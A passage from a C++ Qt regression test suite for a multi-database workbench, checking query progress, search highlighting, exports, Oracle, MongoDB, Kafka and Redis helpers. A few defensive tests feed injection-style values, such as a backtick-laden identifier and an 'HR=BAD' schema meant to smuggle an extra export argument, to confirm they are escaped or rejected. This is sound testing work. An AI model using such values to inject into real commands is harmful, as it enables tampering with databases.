        const QString tip = gridModel.data(gridModel.index(0, 0), Qt::ToolTipRole).toString();
        QVERIFY(display.startsWith(QStringLiteral("2023-11-14")));
        QVERIFY(tip.contains(QStringLiteral("原始值: 1700000000")));
    }
}

void WorkbenchRegressionTest::testSprintOMultiSqlProgressHighlightFreqFavoritesXlsxAndJdbcProps() {
    // 1. Multi-SQL statement execution live progress & elapsed reset (#16784, #16762)
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString dbPath = dir.filePath(QStringLiteral("sprint_o_progress.sqlite"));
        {
            QFile f(dbPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
        }
        quesail::ConnectionProfile sqlite;
        sqlite.id = QStringLiteral("sprint-o-progress");
        sqlite.name = QStringLiteral("SprintOProgress");
        sqlite.driver = quesail::DatabaseKind::SQLite;
        sqlite.database = dbPath;

        quesail::QueryService service;
        QSignalSpy progressSpy(&service, &quesail::QueryService::statementProgress);
        QSignalSpy completedSpy(&service, &quesail::QueryService::completed);
        QVERIFY(service.run(sqlite, QStringLiteral("SELECT 1 AS a; SELECT 2 AS b;"), quesail::QueryLimits{}, {}));
        QVERIFY(completedSpy.wait(5000));
        QVERIFY(progressSpy.count() >= 4);

        QueryPane pane({sqlite}, quesail::WorkspaceTabKind::Query);
        pane.summary->setText(QStringLiteral("1 条 · 999 ms"));
        pane.messages->setPlainText(QStringLiteral("stale line"));
        pane.startExecution(false, quesail::TransactionAction::None);
        QCOMPARE(pane.summary->text(), QStringLiteral("正在执行…"));
        QVERIFY(pane.messages->toPlainText().isEmpty());

        quesail::StatementExecutionProgress p1;
        p1.statementIndex = 1;
        p1.totalStatements = 2;
        p1.sqlPreview = QStringLiteral("SELECT 1 AS a");
        p1.completed = false;
        pane.onStatementProgress(p1);
        QVERIFY(pane.summary->text().contains(QStringLiteral("正在执行第 1 / 2 条")));

        p1.completed = true;
        p1.succeeded = true;
        p1.elapsedMs = 12;
        p1.rowOrAffectedCount = 1;
        pane.onStatementProgress(p1);
        QVERIFY(pane.summary->text().contains(QStringLiteral("已执行 1 / 2 条")));
        QVERIFY(pane.messages->toPlainText().contains(QStringLiteral("#1/2 [成功] 12 ms")));
        QCOMPARE(pane.executedStatements().size(), 1);
    }

    // 2. Result highlight-locate search keeping context rows visible (#16798)
    {
        ResultModel model;
        quesail::QueryResult qr;
        qr.columns = {QStringLiteral("id"), QStringLiteral("city")};
        qr.rows = {{1, QStringLiteral("Hangzhou")}, {2, QStringLiteral("Shanghai")}, {3, QStringLiteral("Hangzhou Bay")}};
        model.setResult(qr);
        model.setSearchHighlight(QStringLiteral("hangzhou"), false);
        QCOMPARE(model.rowCount(), 3);
        QCOMPARE(model.searchMatches().size(), 2);
        QCOMPARE(model.currentSearchMatchIndex(), 0);
        const QVariant focusedBg = model.data(model.index(0, 1), Qt::BackgroundRole);
        const QVariant otherBg = model.data(model.index(2, 1), Qt::BackgroundRole);
        QVERIFY(focusedBg.isValid());
        QVERIFY(otherBg.isValid());
        QVERIFY(focusedBg != otherBg);
        QVERIFY(!model.data(model.index(1, 1), Qt::BackgroundRole).isValid());
        const auto nextMatch = model.navigateSearchMatch(1);
        QVERIFY(nextMatch.has_value());
        QCOMPARE(nextMatch->row, 2);
        const auto wrappedMatch = model.navigateSearchMatch(1);
        QVERIFY(wrappedMatch.has_value());
        QCOMPARE(wrappedMatch->row, 0);

        quesail::ConnectionProfile sqlite;
        sqlite.driver = quesail::DatabaseKind::SQLite;
        QueryPane pane({sqlite}, quesail::WorkspaceTabKind::Query);
        auto *locateBtn = pane.findChild<QToolButton *>(QStringLiteral("queryResultLocateSearch"));
        QVERIFY(locateBtn != nullptr);
        QVERIFY(pane.findChild<QLineEdit *>(QStringLiteral("queryResultSearchInput")) != nullptr);
    }

    // 3. Column value frequency analysis & sorting (#16607)
    {
        QVector<QVariant> vals{QStringLiteral("20"), QStringLiteral("3"), QStringLiteral("20"), QVariant(), QStringLiteral("3"), QStringLiteral("3")};
        auto res = quesail::computeValueFrequencies(vals);
        QCOMPARE(res.totalRows, 6);
        QCOMPARE(res.distinctCount, 3);
        QVERIFY(!res.truncated);
        QCOMPARE(res.entries.first().displayValue, QStringLiteral("3"));
        QCOMPARE(res.entries.first().count, 3);

        quesail::sortValueFrequencies(res.entries, quesail::ValueFrequencySort::ValueAsc);
        QVERIFY(res.entries.at(0).isNull);
        QCOMPARE(res.entries.at(1).displayValue, QStringLiteral("3"));
        QCOMPARE(res.entries.at(2).displayValue, QStringLiteral("20"));

        auto capped = quesail::computeValueFrequencies(vals, 4, 2);
        QCOMPARE(capped.totalRows, 4);
        QCOMPARE(capped.distinctCount, 2);
        QVERIFY(capped.truncated);
    }

    // 4. Connection dialog favorites category persistence (#16614)
    {
        QSettings settings;
        const QVariant prev = settings.value(QStringLiteral("connectionDialog/favoriteDrivers"));
        struct Restore {
            QSettings &s;
            QVariant p;
            ~Restore() {
                if (p.isValid()) s.setValue(QStringLiteral("connectionDialog/favoriteDrivers"), p);
                else s.remove(QStringLiteral("connectionDialog/favoriteDrivers"));
            }
        } guard{settings, prev};

        ConnectionDialog::setFavoriteDrivers({quesail::DatabaseKind::MySQL});
        QVERIFY(ConnectionDialog::favoriteDrivers().contains(quesail::DatabaseKind::MySQL));
        QVERIFY(ConnectionDialog::toggleFavoriteDriver(quesail::DatabaseKind::PostgreSQL));
        QVERIFY(ConnectionDialog::favoriteDrivers().contains(quesail::DatabaseKind::PostgreSQL));
        QVERIFY(!ConnectionDialog::toggleFavoriteDriver(quesail::DatabaseKind::PostgreSQL));
        QVERIFY(!ConnectionDialog::favoriteDrivers().contains(quesail::DatabaseKind::PostgreSQL));
        quesail::QueryService svc;
        quesail::ConnectionProfile draft;
        ConnectionDialog dlg(draft, false, {}, svc, nullptr, true);
        auto *favFilterBtn = dlg.findChild<QPushButton *>(QStringLiteral("connectionFavoritesOnly"));
        QVERIFY(favFilterBtn != nullptr);
        QVERIFY(favFilterBtn->isCheckable());
        favFilterBtn->setChecked(true);
        auto *mysqlCard = dlg.findChild<QToolButton *>(QStringLiteral("choose_mysql"));
        auto *pgCard = dlg.findChild<QToolButton *>(QStringLiteral("choose_postgres"));
        QVERIFY(mysqlCard != nullptr && pgCard != nullptr);
        QVERIFY(!mysqlCard->isHidden());
        QVERIFY(pgCard->isHidden());
    }

    // 5. Excel (XLSX) export header styles (#16856)
    {
        quesail::QueryResult qr;
        qr.columns = {QStringLiteral("user_id"), QStringLiteral("status")};
        qr.rows = {{1, QStringLiteral("active")}};

        quesail::ExportOptions optCombined;
        optCombined.xlsxHeaderMode = quesail::XlsxHeaderMode::NameAndComment;
        optCombined.columnComments = {QStringLiteral("用户编号"), QStringLiteral("")};
        QTemporaryDir xlsxDir;
        QVERIFY(xlsxDir.isValid());
        const QString combinedPath = xlsxDir.filePath(QStringLiteral("combined.xlsx"));
        quesail::exportResultFile(combinedPath, qr, quesail::ResultExportFormat::Xlsx,
                                  quesail::DatabaseKind::MySQL, QStringLiteral("users"),
                                  {quesail::cancellation(), {}}, {}, false, {}, optCombined);
        const auto combinedPreview = quesail::readXlsxPreview(combinedPath);
        QCOMPARE(combinedPreview.columns.at(0), QStringLiteral("user_id (用户编号)"));
        QCOMPARE(combinedPreview.columns.at(1), QStringLiteral("status"));

        quesail::ExportOptions optTwoRow;
        optTwoRow.xlsxHeaderMode = quesail::XlsxHeaderMode::TwoRowNameAndComment;
        optTwoRow.columnComments = {QStringLiteral("用户编号"), QStringLiteral("状态")};
        const QString twoRowPath = xlsxDir.filePath(QStringLiteral("two_row.xlsx"));
        quesail::exportResultFile(twoRowPath, qr, quesail::ResultExportFormat::Xlsx,
                                  quesail::DatabaseKind::MySQL, QStringLiteral("users"),
                                  {quesail::cancellation(), {}}, {}, false, {}, optTwoRow);
        const auto twoRowPreview = quesail::readXlsxPreview(twoRowPath);
        QCOMPARE(twoRowPreview.columns, QStringList({QStringLiteral("user_id"), QStringLiteral("status")}));
        QCOMPARE(twoRowPreview.rows.size(), 2);
        QCOMPARE(twoRowPreview.rows.first().at(0).toString(), QStringLiteral("用户编号"));
        QCOMPARE(twoRowPreview.rows.first().at(1).toString(), QStringLiteral("状态"));
    }

    // 6. Structured JDBC driver properties parsing & secret filtering (#16576)
    {
        const QString raw = QStringLiteral("# comment\nuseSSL=false; password=leak; connectTimeout=5000\npwd=secret\ncharacterEncoding=utf8");
        const auto parsed = ConnectionOptionsEditor::parseJdbcDriverProperties(raw);
        QCOMPARE(parsed.size(), 3);
        QCOMPARE(parsed.at(0), qMakePair(QStringLiteral("useSSL"), QStringLiteral("false")));
        QCOMPARE(parsed.at(1), qMakePair(QStringLiteral("connectTimeout"), QStringLiteral("5000")));
        QCOMPARE(parsed.at(2), qMakePair(QStringLiteral("characterEncoding"), QStringLiteral("utf8")));
        const QString formatted = ConnectionOptionsEditor::formatJdbcDriverProperties(
            {{QStringLiteral("password"), QStringLiteral("bad")},
             {QStringLiteral("loginTimeout"), QStringLiteral("15")},
             {QStringLiteral("loginTimeout"), QStringLiteral("30")}});
        QCOMPARE(formatted, QStringLiteral("loginTimeout=30"));

        QWidget host;
        ConnectionOptionsEditor editor(&host);
        quesail::ConnectionProfile jdbc;
        jdbc.driver = quesail::DatabaseKind::CustomJdbc;
        jdbc.advanced.extraOptions = QStringLiteral("fetchSize=200\nuseUnicode=true");
        editor.setProfile(jdbc);
        auto *table = editor.advancedPage->findChild<QTableWidget *>(QStringLiteral("connection_jdbcPropertiesTable"));
        QVERIFY(table != nullptr);
        QCOMPARE(table->rowCount(), 2);
        QCOMPARE(table->item(0, 0)->text(), QStringLiteral("fetchSize"));
        QCOMPARE(table->item(1, 1)->text(), QStringLiteral("true"));
    }
}

void WorkbenchRegressionTest::testSprintOBugFixesAndRegressions() {
    // Bug #16742: Oracle 10g SYS.ALL_INDEXES lacks VISIBILITY column; fallback query succeeds on ORA-00904
    {
        const QString modernSql = quesail::oracleIndexMetadataSql(QStringLiteral("'HR'"), QStringLiteral("'EMP'"), true);
        const QString legacySql = quesail::oracleIndexMetadataSql(QStringLiteral("'HR'"), QStringLiteral("'EMP'"), false);
        QVERIFY(modernSql.contains(QStringLiteral("i.VISIBILITY")));
        QVERIFY(legacySql.contains(QStringLiteral("'VISIBLE' AS VISIBILITY")));
        QVERIFY(!legacySql.contains(QStringLiteral("i.VISIBILITY")));

        struct Oracle10gSpyDatabase final : quesail::Database {
            QStringList executedSql;
            quesail::QueryResult execute(const QString &sql, quesail::QueryLimits,
                                         const quesail::Cancellation &) override {
                executedSql << sql;
                quesail::QueryResult res;
                if (sql.contains(QStringLiteral("SYS.ALL_INDEXES")) &&
                    sql.contains(QStringLiteral("i.VISIBILITY"))) {
                    res.error = QStringLiteral("ORA-00904: \"I\".\"VISIBILITY\": invalid identifier");
                    return res;
                }
                if (sql.contains(QStringLiteral("SYS.ALL_INDEXES")) &&
                    sql.contains(QStringLiteral("'VISIBLE' AS VISIBILITY"))) {
                    res.columns = {QStringLiteral("INDEX_NAME"), QStringLiteral("UNIQUENESS"),
                                   QStringLiteral("INDEX_TYPE"), QStringLiteral("OWNER"),
                                   QStringLiteral("PARTITIONED"), QStringLiteral("VISIBILITY")};
                    res.rows = {{QStringLiteral("IDX_EMP_NAME"), QStringLiteral("NONUNIQUE"),
                                 QStringLiteral("NORMAL"), QStringLiteral("HR"),
                                 QStringLiteral("NO"), QStringLiteral("VISIBLE")}};
                    return res;
                }
                if (sql.contains(QStringLiteral("DBMS_METADATA.GET_DDL"))) {
                    res.columns = {QStringLiteral("DDL")};
                    res.rows = {{QStringLiteral("CREATE INDEX \"HR\".\"IDX_EMP_NAME\" ON \"HR\".\"EMP\" (\"NAME\")")}};
                    return res;
                }
                return res;
            }
            QStringList tables() override { return {}; }
            QString serverVersion() override { return QStringLiteral("10.2.0.5"); }
        };

        Oracle10gSpyDatabase spyDb;
        quesail::ConnectionProfile dmProfile;
        dmProfile.driver = quesail::DatabaseKind::Dameng;
        dmProfile.database = QStringLiteral("HR");
        quesail::TableDefinition def;
        def.node.kind = QStringLiteral("table");
        def.node.schema = QStringLiteral("HR");
        def.node.object = def.node.name = QStringLiteral("EMP");
        quesail::TableColumn c;
        c.name = c.originalName = QStringLiteral("NAME");
        c.type = QStringLiteral("VARCHAR2(64)");
        def.columns = {c};

        quesail::readTableDetails(spyDb, dmProfile, def, quesail::cancellation());
        QVERIFY(def.detailsLoaded);
        QVERIFY(std::any_of(def.objects.cbegin(), def.objects.cend(), [](const quesail::TableObject &o) {
            return o.kind == quesail::TableObjectKind::Index && o.name == QStringLiteral("IDX_EMP_NAME");
        }));
        QVERIFY(std::any_of(spyDb.executedSql.cbegin(), spyDb.executedSql.cend(), [](const QString &s) {
            return s.contains(QStringLiteral("'VISIBLE' AS VISIBILITY"));
        }));
    }

    // Bug #16814, #16866, #16799, #16764: identifier quoting, empty selection safety, and safety analysis
    {
        QCOMPARE(quesail::quoteIdentifier(QStringLiteral("weird`col"), quesail::DatabaseKind::MySQL,
                                          quesail::IdentifierQuoting::Minimal),
                 QStringLiteral("`weird``col`"));
        QCOMPARE(quesail::formatDelimitedTextAsInList(QStringLiteral("   \n\t "), true), QString());
        const auto emptyFreq = quesail::computeValueFrequencies({});
        QCOMPARE(emptyFreq.totalRows, 0);
        QCOMPARE(emptyFreq.distinctCount, 0);
        QVERIFY(!emptyFreq.truncated);
    }
}

void WorkbenchRegressionTest::testSprintPFeatures() {
    // P1: MongoDB JSON view formatting modes & QueryPane toggle controls
    {
        QSettings settings;
        const bool hadMode = settings.contains(QStringLiteral("queryPane/mongoViewMode"));
        const QVariant oldMode = settings.value(QStringLiteral("queryPane/mongoViewMode"));
        const bool hadFmt = settings.contains(QStringLiteral("queryPane/mongoJsonFormat"));
        const QVariant oldFmt = settings.value(QStringLiteral("queryPane/mongoJsonFormat"));
        auto restoreSettings = qScopeGuard([&] {
            if (hadMode)
                settings.setValue(QStringLiteral("queryPane/mongoViewMode"), oldMode);
            else
                settings.remove(QStringLiteral("queryPane/mongoViewMode"));
            if (hadFmt)
                settings.setValue(QStringLiteral("queryPane/mongoJsonFormat"), oldFmt);
            else
                settings.remove(QStringLiteral("queryPane/mongoJsonFormat"));
        });

        quesail::QueryResult mongoRes;
        mongoRes.columns = {QStringLiteral("_id"), QStringLiteral("name"), QStringLiteral("doc")};
        mongoRes.rows = {
            {QStringLiteral("65f1"), QStringLiteral("alpha"), QStringLiteral("{\"count\": 3}")},
            {QStringLiteral("65f2"), QStringLiteral("beta"), QStringLiteral("{\"count\": 7}")},
        };

        bool truncated = false;
        const QString indented = quesail::formatMongoResultJson(
            mongoRes, quesail::MongoJsonFormat::RelaxedIndented, 64 * 1024, &truncated);
        QVERIFY(!truncated);
        QVERIFY(indented.contains(QStringLiteral("\"name\": \"alpha\"")));
        QVERIFY(indented.contains(QLatin1Char('\n')));

        const QString compact = quesail::formatMongoResultJson(
            mongoRes, quesail::MongoJsonFormat::RelaxedCompact, 64 * 1024, &truncated);
        QVERIFY(!truncated);
        QVERIFY(!compact.contains(QLatin1Char('\n')));

        const QString canonical = quesail::formatMongoResultJson(
            mongoRes, quesail::MongoJsonFormat::CanonicalIndented, 64 * 1024, &truncated);
        QVERIFY(!truncated);
        QVERIFY(canonical.contains(QStringLiteral("\"name\"")));

        const QString shell = quesail::formatMongoResultJson(
            mongoRes, quesail::MongoJsonFormat::ShellStyle, 64 * 1024, &truncated);
        QVERIFY(!truncated);
        QVERIFY(shell.contains(QStringLiteral("\"beta\"")));

        const QString ndjson = quesail::formatMongoResultJson(
            mongoRes, quesail::MongoJsonFormat::Ndjson, 64 * 1024, &truncated);
        QVERIFY(!truncated);
        QCOMPARE(ndjson.split(QLatin1Char('\n'), Qt::SkipEmptyParts).size(), 2);

        quesail::QueryResult largeMongoRes = mongoRes;
        for (int i = 0; i < 12; ++i)
            largeMongoRes.rows.append({QStringLiteral("65f%1").arg(i + 3), QStringLiteral("item_%1").arg(i), QStringLiteral("{\"count\": 99}")});
        bool smallTruncated = false;
        const QString clipped = quesail::formatMongoResultJson(
            largeMongoRes, quesail::MongoJsonFormat::RelaxedIndented, 256, &smallTruncated);
        QVERIFY(smallTruncated);
        QVERIFY(clipped.contains(QStringLiteral("JSON")));

        quesail::ConnectionProfile mongoProfile;
        mongoProfile.id = QStringLiteral("mongo-test");
        mongoProfile.name = QStringLiteral("mongo-test");
        mongoProfile.driver = quesail::DatabaseKind::MongoDb;
        QueryPane pane({mongoProfile}, quesail::WorkspaceTabKind::Query);
        pane.setConnectionCapabilities(quesail::DatabaseKind::MongoDb, false);

        auto *viewBar = pane.findChild<QWidget *>(QStringLiteral("mongoViewSwitchBar"));
        auto *btnTable = pane.findChild<QToolButton *>(QStringLiteral("mongoViewTable"));
        auto *btnDoc = pane.findChild<QToolButton *>(QStringLiteral("mongoViewDocument"));
        auto *btnJson = pane.findChild<QToolButton *>(QStringLiteral("mongoViewJson"));
        auto *jsonPanel = pane.findChild<QWidget *>(QStringLiteral("mongoJsonPanel"));
        auto *jsonView = pane.findChild<QPlainTextEdit *>(QStringLiteral("mongoJsonView"));
        QVERIFY(viewBar && btnTable && btnDoc && btnJson && jsonPanel && jsonView);
        QVERIFY(!viewBar->isHidden());

        btnJson->click();
        QVERIFY(btnJson->isChecked());
        QVERIFY(!jsonPanel->isHidden());

        btnTable->click();
        QVERIFY(btnTable->isChecked());
        QVERIFY(jsonPanel->isHidden());
    }

    // P2: Expanded EXPLAIN statement support
    {
        QVERIFY(quesail::supportsExplainStatement(quesail::DatabaseKind::PostgreSQL, QStringLiteral("TABLE")));
        QVERIFY(quesail::supportsExplainStatement(quesail::DatabaseKind::PostgreSQL, QStringLiteral("VALUES")));
        QVERIFY(quesail::supportsExplainStatement(quesail::DatabaseKind::PostgreSQL, QStringLiteral("CREATE"), QStringLiteral("TABLE")));
        QVERIFY(quesail::supportsExplainStatement(quesail::DatabaseKind::PostgreSQL, QStringLiteral("EXECUTE")));
        QVERIFY(quesail::supportsExplainStatement(quesail::DatabaseKind::CockroachDb, QStringLiteral("UPSERT")));
        QVERIFY(!quesail::supportsExplainStatement(quesail::DatabaseKind::MySQL, QStringLiteral("UPSERT")));
        QVERIFY(quesail::supportsExplainStatement(quesail::DatabaseKind::DuckDb, QStringLiteral("CREATE"), QStringLiteral("MATERIALIZED")));
        QVERIFY(quesail::supportsExplainStatement(quesail::DatabaseKind::Oracle, QStringLiteral("CREATE"), QStringLiteral("TABLE")));
        QVERIFY(quesail::supportsExplainStatement(quesail::DatabaseKind::ClickHouse, QStringLiteral("INSERT")));
        QVERIFY(!quesail::supportsExplainStatement(quesail::DatabaseKind::ClickHouse, QStringLiteral("DELETE")));
    }

    // P3: StarRocks / Doris / Trino cross-catalog completion prefix extraction
    {
        const QString sql2 = QStringLiteral("SELECT * FROM hive_catalog.");
        const auto p2 = quesail::extractQualifiedCompletionPrefix(
            sql2, sql2.size(), quesail::sql::Dialect::MySQL);
        QVERIFY(p2.has_value());
        QCOMPARE(p2->qualifiers, QStringList({QStringLiteral("hive_catalog")}));
        QCOMPARE(p2->partial, QString());

        const QString sql3 = QStringLiteral("SELECT * FROM analytics.sales_db.ord");
        const auto p3 = quesail::extractQualifiedCompletionPrefix(
            sql3, sql3.size(), quesail::sql::Dialect::MySQL);
        QVERIFY(p3.has_value());
        QCOMPARE(p3->qualifiers, QStringList({QStringLiteral("analytics"), QStringLiteral("sales_db")}));
        QCOMPARE(p3->partial, QStringLiteral("ord"));
    }

    // P4: Kafka topic creation command parsing and node action visibility
    {
        quesail::ConnectionProfile kafkaProfile;
        kafkaProfile.driver = quesail::DatabaseKind::Kafka;
        kafkaProfile.readOnly = false;

        const QString validCmd = QStringLiteral(
            R"({"operation":"create_topic","topic":"orders.events","partitions":6,"replication_factor":3,"configs":{"cleanup.policy":"compact"},"confirm":"orders.events"})");
        const auto parsed = quesail::parseKafkaCommand(kafkaProfile, validCmd);
        QCOMPARE(parsed.operation, quesail::KafkaCommand::Operation::CreateTopic);
        QCOMPARE(parsed.topic, QStringLiteral("orders.events"));
        QCOMPARE(parsed.partitions, 6);
        QCOMPARE(parsed.replicationFactor, 3);
        QCOMPARE(parsed.configs.value(QStringLiteral("cleanup.policy")), QStringLiteral("compact"));

        kafkaProfile.readOnly = true;
        QVERIFY_THROWS_EXCEPTION(std::runtime_error, quesail::parseKafkaCommand(kafkaProfile, validCmd));

        kafkaProfile.readOnly = false;
        const QString badConfirm = QStringLiteral(
            R"({"operation":"create_topic","topic":"orders.events","confirm":"wrong"})");
        QVERIFY_THROWS_EXCEPTION(std::runtime_error, quesail::parseKafkaCommand(kafkaProfile, badConfirm));

        const QString zeroRf = QStringLiteral(
            R"({"operation":"create_topic","topic":"orders.events","replication_factor":0,"confirm":"orders.events"})");
        QVERIFY_THROWS_EXCEPTION(std::runtime_error, quesail::parseKafkaCommand(kafkaProfile, zeroRf));

        QVERIFY(quesail::nodeActions(QStringLiteral("kafkaTopics"), true, quesail::DatabaseKind::Kafka)
                    .contains(quesail::NodeAction::KafkaCommands));
    }

    // P5: Database copy validation and navigation actions
    {
        quesail::DatabaseCopyPlan validPlan;
        validPlan.sourceProfileId = QStringLiteral("src-1");
        validPlan.sourceDatabase = QStringLiteral("app_db");
        validPlan.targetProfileId = QStringLiteral("src-1");
        validPlan.targetDatabase = QStringLiteral("app_db_copy");
        QVERIFY(quesail::validateDatabaseCopyPlan(validPlan).error.isEmpty());

        auto sameTarget = validPlan;
        sameTarget.targetDatabase = QStringLiteral("APP_DB");
        QVERIFY(!quesail::validateDatabaseCopyPlan(sameTarget).error.isEmpty());

        auto emptyTarget = validPlan;
        emptyTarget.targetDatabase.clear();
        QVERIFY(!quesail::validateDatabaseCopyPlan(emptyTarget).error.isEmpty());

        QVERIFY(quesail::nodeActions(QStringLiteral("database"), true, quesail::DatabaseKind::MySQL)
                    .contains(quesail::NodeAction::CopyDatabase));
        QVERIFY(quesail::nodeActions(QStringLiteral("schema"), true, quesail::DatabaseKind::PostgreSQL)
                    .contains(quesail::NodeAction::CopyDatabase));
        QVERIFY(!quesail::nodeActions(QStringLiteral("table"), true, quesail::DatabaseKind::MySQL)
                    .contains(quesail::NodeAction::CopyDatabase));
    }

    // P6: Oracle expdp quick backup argument construction (safe tokens, no password in CLI args)
    {
        const QStringList args = quesail::buildOracleExpdpArguments(
            QStringLiteral("HR"), QStringLiteral("DATA_PUMP_DIR"), QStringLiteral("hr_backup.dmp"),
            QStringLiteral("hr_backup.log"), 4, true, QStringLiteral("SYSTIMESTAMP"));
        QVERIFY(args.contains(QStringLiteral("SCHEMAS=HR")));
        QVERIFY(args.contains(QStringLiteral("DIRECTORY=DATA_PUMP_DIR")));
        QVERIFY(args.contains(QStringLiteral("DUMPFILE=hr_backup.dmp")));
        QVERIFY(args.contains(QStringLiteral("LOGFILE=hr_backup.log")));
        QVERIFY(args.contains(QStringLiteral("COMPRESSION=ALL")));
        QVERIFY(args.contains(QStringLiteral("PARALLEL=4")));
        QVERIFY(args.contains(QStringLiteral("FLASHBACK_TIME=SYSTIMESTAMP")));
        for (const QString &arg : args)
            QVERIFY(!arg.contains(QStringLiteral("password"), Qt::CaseInsensitive));

        QVERIFY_THROWS_EXCEPTION(
            std::runtime_error,
            quesail::buildOracleExpdpArguments(QStringLiteral("HR=BAD"), QStringLiteral("DIR"),
                                               QStringLiteral("out.dmp")));
    }
}

void WorkbenchRegressionTest::testSprintPBugFixesAndRegressions() {
    // P7: Oracle 11g CONNECT BY / START WITH hierarchical queries bypass ROWNUM wrapper
    {
        const QString connectBySql =
            QStringLiteral("SELECT employee_id, manager_id FROM emp START WITH manager_id IS NULL CONNECT BY PRIOR employee_id = manager_id");
        QVERIFY(quesail::sqlContainsOracleHierarchicalClause(connectBySql));
        QVERIFY(quesail::shouldBypassOracleRownumWrapper(quesail::DatabaseKind::Oracle, connectBySql));
        QVERIFY(quesail::shouldBypassOracleRownumWrapper(quesail::DatabaseKind::OceanBaseOracle, connectBySql));
        QVERIFY(!quesail::shouldBypassOracleRownumWrapper(quesail::DatabaseKind::MySQL, connectBySql));
        QVERIFY(!quesail::shouldBypassOracleRownumWrapper(quesail::DatabaseKind::Oracle,
                                                          QStringLiteral("SELECT * FROM emp")));
    }

    // P8: Redis key search completeness hints (COUNT and max empty-page budget)
    {
        quesail::RedisScanRequest plainReq;
        QCOMPARE(quesail::redisScanCountHint(plainReq), 64);
        QCOMPARE(quesail::redisScanMaxEmptyPages(plainReq), 4);

        quesail::RedisScanRequest patternReq;
        patternReq.pattern = QByteArray("session:*");
        QCOMPARE(quesail::redisScanCountHint(patternReq), 500);
        QCOMPARE(quesail::redisScanMaxEmptyPages(patternReq), 32);

        quesail::RedisScanRequest valueReq;
        valueReq.valueContains = QByteArray("token");
        QCOMPARE(quesail::redisScanCountHint(valueReq), 500);
        QCOMPARE(quesail::redisScanMaxEmptyPages(valueReq), 32);
    }

    // P9: Oracle CLOB chunked reading & >4000-byte SQL INSERT TO_CLOB concatenation
    {
        const QByteArray fullClob = QByteArray(12, 'A') + QByteArray(10, 'B');
        bool truncated = false;
        bool badOffset = false;
        int calls = 0;
        const QByteArray readBack = quesail::readBoundedClobChunks(
            static_cast<quint64>(fullClob.size()), 1024, &truncated,
            [&](quint64 charOffset, quint64 charCount) -> QByteArray {
                ++calls;
                if (charOffset < 1)
                    badOffset = true;
                const int start = static_cast<int>(charOffset - 1);
                const int len = qMin(8, static_cast<int>(charCount));
                return fullClob.mid(start, len);
            });
        QVERIFY(!badOffset);
        QVERIFY(!truncated);
        QCOMPARE(readBack, fullClob);
        QVERIFY(calls >= 2);

        bool cappedTruncated = false;
        const QByteArray capped = quesail::readBoundedClobChunks(
            100, 10, &cappedTruncated,
            [](quint64, quint64 count) { return QByteArray(static_cast<int>(qMin<quint64>(count, 8)), 'Z'); });
        QVERIFY(cappedTruncated);
        QCOMPARE(capped.size(), 10);

        quesail::QueryResult bigClobResult;
        bigClobResult.columns = {QStringLiteral("ID"), QStringLiteral("BODY")};
        QString longText = QStringLiteral("头'尾");
        longText += QString(1600, QChar(0x4E2D)); // 4800 UTF-8 bytes
        longText += QString::fromUtf8("\xF0\x9F\x98\x80"); // 4-byte surrogate pair at end
        bigClobResult.rows = {{1, longText}};
        const QByteArray sqlOut = quesail::exportInsertRows(
            bigClobResult, quesail::DatabaseKind::Oracle, QStringLiteral("HR"), QStringLiteral("DOCS"),
            quesail::cancellation());
        const QString sqlText = QString::fromUtf8(sqlOut);
        QVERIFY(sqlText.contains(QStringLiteral("TO_CLOB('")));
        QVERIFY(sqlText.contains(QStringLiteral("') || TO_CLOB('")));
        QVERIFY(sqlText.contains(QStringLiteral("头''尾")));
        QVERIFY(sqlText.contains(QString::fromUtf8("\xF0\x9F\x98\x80")));
    }

    // P10: HighGo / PostgreSQL partial index WHERE clause parsing with INCLUDE / WITH / TABLESPACE
    {
        quesail::TableObject idx;
        idx.kind = quesail::TableObjectKind::Index;
        idx.name = QStringLiteral("idx_orders_active");
        const QString ddl = QStringLiteral(
            "CREATE INDEX idx_orders_active ON public.orders USING btree (customer_id, created_at DESC) "
            "INCLUDE (total_amount) WITH (fillfactor='80') TABLESPACE pg_default WHERE (deleted_at IS NULL)");
        quesail::parseIndexDefinition(idx, ddl, quesail::DatabaseKind::HighGo);
        QCOMPARE(idx.method, QStringLiteral("btree"));
        QCOMPARE(idx.expression, QStringLiteral("customer_id, created_at DESC"));
        QCOMPARE(idx.predicate, QStringLiteral("(deleted_at IS NULL)"));
    }

    // P11: ClickHouse Float32 filter precision
    {
        QCOMPARE(quesail::clickHouseTypedFilterExpression(QStringLiteral("Float32"), QStringLiteral("?"), QStringLiteral("?")),
                 QStringLiteral("toFloat32(?)"));
        QCOMPARE(quesail::clickHouseTypedFilterExpression(QStringLiteral("Nullable(Float32)"), QStringLiteral("?"), QStringLiteral("?")),
                 QStringLiteral("CAST(toFloat32OrNull(?), ?)"));
        const QString filterSql = quesail::buildQuickFilterSql(
            QStringLiteral("score"), QVariant::fromValue(0.25f),
            quesail::QuickFilterOp::Equals, quesail::DatabaseKind::ClickHouse);
        QCOMPARE(filterSql, QStringLiteral("`score` = toFloat32(0.25)"));
    }

    // P12: PostgreSQL / Cloudberry / HighGo search_path preserves schema ahead of pg_catalog
    {
        for (const auto kind : {quesail::DatabaseKind::PostgreSQL, quesail::DatabaseKind::Cloudberry}) {
            const QString sql = quesail::postgresSchemaSearchPathSql(kind, QStringLiteral("dev"));
            QCOMPARE(sql, QStringLiteral("SET search_path TO \"dev\""));
            QVERIFY(!sql.contains(QStringLiteral("pg_catalog")));
        }
        const QString hgSql = quesail::postgresSchemaSearchPathSql(quesail::DatabaseKind::HighGo, QStringLiteral("dev"));
        QCOMPARE(hgSql, QStringLiteral("SET search_path TO U&\"dev\""));
        QVERIFY(!hgSql.contains(QStringLiteral("pg_catalog")));

        struct SearchPathSpyDb final : quesail::Database {
            QStringList executedSql;
            quesail::QueryResult execute(const QString &sql, quesail::QueryLimits,
                                         const quesail::Cancellation &) override {
                executedSql << sql;
                return {};
            }
            quesail::QueryResult executeBound(const QString &, const QVector<QVariant> &,
                                              quesail::QueryLimits,
                                              const quesail::Cancellation &) override {
                quesail::QueryResult res;
                res.columns = {QStringLiteral("ok")};
                res.rows = {{1}};
                return res;
            }
            QStringList tables() override { return {}; }
            QString serverVersion() override { return QStringLiteral("7.1"); }
        };
        SearchPathSpyDb spyDb;
        quesail::ConnectionProfile gpProfile;
        gpProfile.driver = quesail::DatabaseKind::Cloudberry;
        quesail::applyQuerySchema(spyDb, gpProfile, QStringLiteral("analytics"), quesail::cancellation());
